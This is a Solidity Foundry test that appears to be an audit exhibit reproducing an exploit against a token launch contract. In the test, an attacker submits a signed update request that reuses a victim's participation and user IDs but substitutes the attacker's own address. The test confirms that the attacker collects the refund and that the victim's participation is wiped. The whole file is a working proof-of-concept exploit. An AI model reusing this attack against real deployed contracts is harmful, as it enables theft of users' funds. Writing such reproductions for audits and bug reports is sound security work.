// SPDX-License-Identifier: UNLICENSED
pragma solidity ^0.8.22;

import "./ExhibitHarness.sol";
import "../Launch.Participate.t.sol";
import "../../src/Launch.sol";
import "../../src/Types.sol";

contract Exploit_378_L09_r1 is ExhibitHarness {
    address constant ATTACKER = address(0xBEEF);
    bytes32 constant VICTIM_PART_ID = bytes32("victimPart");
    bytes32 constant NEW_PART_ID = bytes32("attackerNewPart");
    bytes32 constant VICTIM_USER_ID = bytes32(uint256(1));

    function exploit() internal override {
        _victim(user1);
        _attacker(ATTACKER);
        _protocol(address(launch));
        _measureToken(address(currency));
        _impact("token_decimals", 18);
        _impact("cond_admin_action", 1);

        _setupLaunchGroup();
        _createVictimParticipation();

        uint256 attackAmount = 500 * 10 ** launch.tokenDecimals();
        UpdateParticipationRequest memory req = _buildRequest(attackAmount);
        bytes memory sig = _signRequest(abi.encode(req));
        bytes memory data = abi.encodeCall(Launch.updateParticipation, (req, sig));

        uint256 balBefore = currency.balanceOf(ATTACKER);
        vm.prank(ATTACKER);
        bool ok = _bypass("attacker updates victim participation", address(launch), data);
        assertTrue(ok, "bypass failed");
        assertEq(currency.balanceOf(ATTACKER) - balBefore, attackAmount, "attacker did not receive refund");
        assertEq(launch.getParticipationInfo(VICTIM_PART_ID).tokenAmount, 0, "victim participation not cleared");
    }

    function _createVictimParticipation() private {
        bytes32[] memory ids = new bytes32[](1);
        ids[0] = VICTIM_PART_ID;
        address[] memory users = new address[](1);
        users[0] = user1;
        _setupParticipations(ids, users);
    }

    function _buildRequest(uint256 tokenAmount) private view returns (UpdateParticipationRequest memory) {
        return UpdateParticipationRequest({
            chainId: block.chainid,
            launchId: testLaunchId,
            launchGroupId: testLaunchGroupId,
            prevLaunchParticipationId: VICTIM_PART_ID,
            newLaunchParticipationId: NEW_PART_ID,
            userId: VICTIM_USER_ID,
            userAddress: ATTACKER,
            tokenAmount: tokenAmount,
            currency: address(currency),
            requestExpiresAt: block.timestamp + 1 hours
        });
    }
}
